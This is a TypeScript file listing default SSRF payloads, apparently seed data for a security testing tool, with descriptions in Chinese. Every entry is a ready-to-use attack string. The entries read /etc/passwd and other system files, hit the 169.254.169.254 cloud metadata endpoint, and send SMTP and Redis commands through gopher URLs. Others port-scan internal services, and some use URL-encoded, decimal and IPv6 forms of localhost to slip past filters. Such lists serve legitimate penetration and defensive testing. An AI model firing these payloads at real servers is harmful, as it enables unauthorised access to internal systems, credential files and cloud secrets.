import type { SSRFPayload, PayloadCategory } from '../types';

export const defaultPayloads: Omit<SSRFPayload, 'id' | 'createdAt' | 'updatedAt'>[] = [
  // File Protocol Payloads
  {
    name: 'File Protocol - /etc/passwd',
    description: '讀取系統密碼檔案',
    payload: 'file:///etc/passwd',
    category: 'file_protocol' as PayloadCategory,
    tags: ['file', 'passwd', 'linux'],
  },
  {
    name: 'File Protocol - Windows hosts',
    description: '讀取 Windows hosts 檔案',
    payload: 'file:///C:/Windows/System32/drivers/etc/hosts',
    category: 'file_protocol' as PayloadCategory,
    tags: ['file', 'hosts', 'windows'],
  },
  {
    name: 'File Protocol - /proc/version',
    description: '讀取 Linux 核心版本資訊',
    payload: 'file:///proc/version',
    category: 'file_protocol' as PayloadCategory,
    tags: ['file', 'proc', 'linux', 'version'],
  },

  // HTTP Protocol Payloads
  {
    name: 'HTTP - Localhost Port Scan',
    description: '掃描本地主機常用端口',
    payload: 'http://127.0.0.1:22',
    category: 'http_protocol' as PayloadCategory,
    tags: ['http', 'localhost', 'port-scan'],
  },
  {
    name: 'HTTP - Internal Network',
    description: '存取內部網路資源',
    payload: 'http://192.168.1.1',
    category: 'http_protocol' as PayloadCategory,
    tags: ['http', 'internal', 'network'],
  },
  {
    name: 'HTTP - Cloud Metadata',
    description: '存取雲端服務中繼資料',
    payload: 'http://169.254.169.254/latest/meta-data/',
    category: 'http_protocol' as PayloadCategory,
    tags: ['http', 'cloud', 'metadata', 'aws'],
  },

  // Gopher Protocol Payloads
  {
    name: 'Gopher - SMTP',
    description: '透過 Gopher 協定發送 SMTP 命令',
    payload: 'gopher://127.0.0.1:25/_HELO%20test%0AMail%20From:%20test@test.com%0ARCPT%20To:%20victim@example.com%0ADATA%0ASubject:%20Test%0ATest%20Message%0A.%0AQUIT%0A',
    category: 'gopher_protocol' as PayloadCategory,
    tags: ['gopher', 'smtp', 'email'],
  },
  {
    name: 'Gopher - Redis',
    description: '透過 Gopher 協定存取 Redis',
    payload: 'gopher://127.0.0.1:6379/_INFO%0A',
    category: 'gopher_protocol' as PayloadCategory,
    tags: ['gopher', 'redis', 'database'],
  },

  // FTP Protocol Payloads
  {
    name: 'FTP - Anonymous Login',
    description: '嘗試匿名登入 FTP 服務',
    payload: 'ftp://anonymous:anonymous@127.0.0.1',
    category: 'ftp_protocol' as PayloadCategory,
    tags: ['ftp', 'anonymous', 'login'],
  },

  // LDAP Protocol Payloads
  {
    name: 'LDAP - Directory Query',
    description: '查詢 LDAP 目錄服務',
    payload: 'ldap://127.0.0.1:389/',
    category: 'ldap_protocol' as PayloadCategory,
    tags: ['ldap', 'directory', 'query'],
  },

  // Dict Protocol Payloads
  {
    name: 'Dict - Port Scan',
    description: '使用 Dict 協定進行端口掃描',
    payload: 'dict://127.0.0.1:11211/',
    category: 'dict_protocol' as PayloadCategory,
    tags: ['dict', 'port-scan', 'memcached'],
  },

  // Custom Payloads
  {
    name: 'Custom - URL Encoding',
    description: '使用 URL 編碼繞過過濾器',
    payload: 'http://%6c%6f%63%61%6c%68%6f%73%74',
    category: 'custom' as PayloadCategory,
    tags: ['custom', 'encoding', 'bypass'],
  },
  {
    name: 'Custom - IPv6 Localhost',
    description: '使用 IPv6 格式存取本地主機',
    payload: 'http://[::1]:80',
    category: 'custom' as PayloadCategory,
    tags: ['custom', 'ipv6', 'localhost'],
  },
  {
    name: 'Custom - Decimal IP',
    description: '使用十進位 IP 地址',
    payload: 'http://2130706433',
    category: 'custom' as PayloadCategory,
    tags: ['custom', 'decimal', 'ip'],
  },
];
